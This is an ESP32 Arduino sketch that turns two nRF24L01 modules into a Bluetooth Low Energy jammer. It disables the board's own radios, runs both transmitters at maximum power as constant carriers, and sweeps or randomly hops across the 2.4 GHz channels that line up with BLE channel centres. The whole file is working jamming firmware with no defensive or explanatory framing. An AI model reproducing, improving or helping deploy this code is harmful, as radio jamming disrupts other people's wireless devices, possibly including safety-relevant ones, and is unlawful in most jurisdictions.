#include "RF24.h"
#include <SPI.h>
#include "esp_bt.h"
#include "esp_wifi.h"
#include "esp_random.h"

SPIClass *sp = nullptr;
SPIClass *hp = nullptr;

RF24 radio(16, 15, 16000000);
RF24 radio1(22, 21, 16000000);

// BLE-targeted channel list (nRF24 channels at BLE channel centers)
const byte ble_channels[] = {
   2,  4,  6,  8, 10, 12, 14, 16, 18, 20,
  22, 24, 26, 28, 30, 32, 34, 36, 38, 40,
  42, 44, 46, 48, 50, 52, 54, 56, 58, 60,
  62, 64, 66, 68, 70, 72, 74, 76, 78, 80
};
const size_t BLE_COUNT = sizeof(ble_channels) / sizeof(ble_channels[0]);

// Sweep state — index into ble_channels[]
int sweepIdxA = 0;
int sweepIdxB = 20;  // start radio1 mid-list for spectral diversity

// Structured sweep through BLE channels only.
// radio steps forward through the list, radio1 steps with a different stride.
void sweep() {
  radio.setChannel(ble_channels[sweepIdxA]);
  radio1.setChannel(ble_channels[sweepIdxB]);

  sweepIdxA = (sweepIdxA + 1) % BLE_COUNT;
  sweepIdxB = (sweepIdxB + 3) % BLE_COUNT;  // stride of 3 keeps radio1 spread differently
}

// Random hop within the BLE channel list only.
void random() {
  radio.setChannel(ble_channels[random(BLE_COUNT)]);
  radio1.setChannel(ble_channels[random(BLE_COUNT)]);
  delayMicroseconds(40 + random(60));
}

void initSP() {
  sp = new SPIClass(VSPI);
  sp->begin();
  if (radio1.begin(sp)) {
    Serial.println("SP Started!");
    radio1.setAutoAck(false);
    radio1.stopListening();
    radio1.setRetries(0, 0);
    radio1.setPALevel(RF24_PA_MAX, true);
    radio1.setDataRate(RF24_2MBPS);
    radio1.setCRCLength(RF24_CRC_DISABLED);
    radio1.startConstCarrier(RF24_PA_MAX, ble_channels[sweepIdxB]);
  } else {
    Serial.println("SP couldn't start!");
  }
}

void initHP() {
  hp = new SPIClass(HSPI);
  hp->begin();
  if (radio.begin(hp)) {
    Serial.println("HP Started!");
    radio.setAutoAck(false);
    radio.stopListening();
    radio.setRetries(0, 0);
    radio.setPALevel(RF24_PA_MAX, true);
    radio.setDataRate(RF24_2MBPS);
    radio.setCRCLength(RF24_CRC_DISABLED);
    radio.startConstCarrier(RF24_PA_MAX, ble_channels[sweepIdxA]);
  } else {
    Serial.println("HP couldn't start!");
  }
}

void setup() {
  Serial.begin(115200);
  delay(100);

  esp_wifi_disconnect();
  esp_wifi_stop();
  esp_wifi_deinit();
  esp_bt_controller_disable();
  esp_bt_controller_deinit();

  randomSeed(esp_random());

  Serial.println("\n=== nRF24 Jammer (BLE-targeted) ===");

  initHP();
  delay(10);
  initSP();
}

void loop() {
  sweep();
  random();
}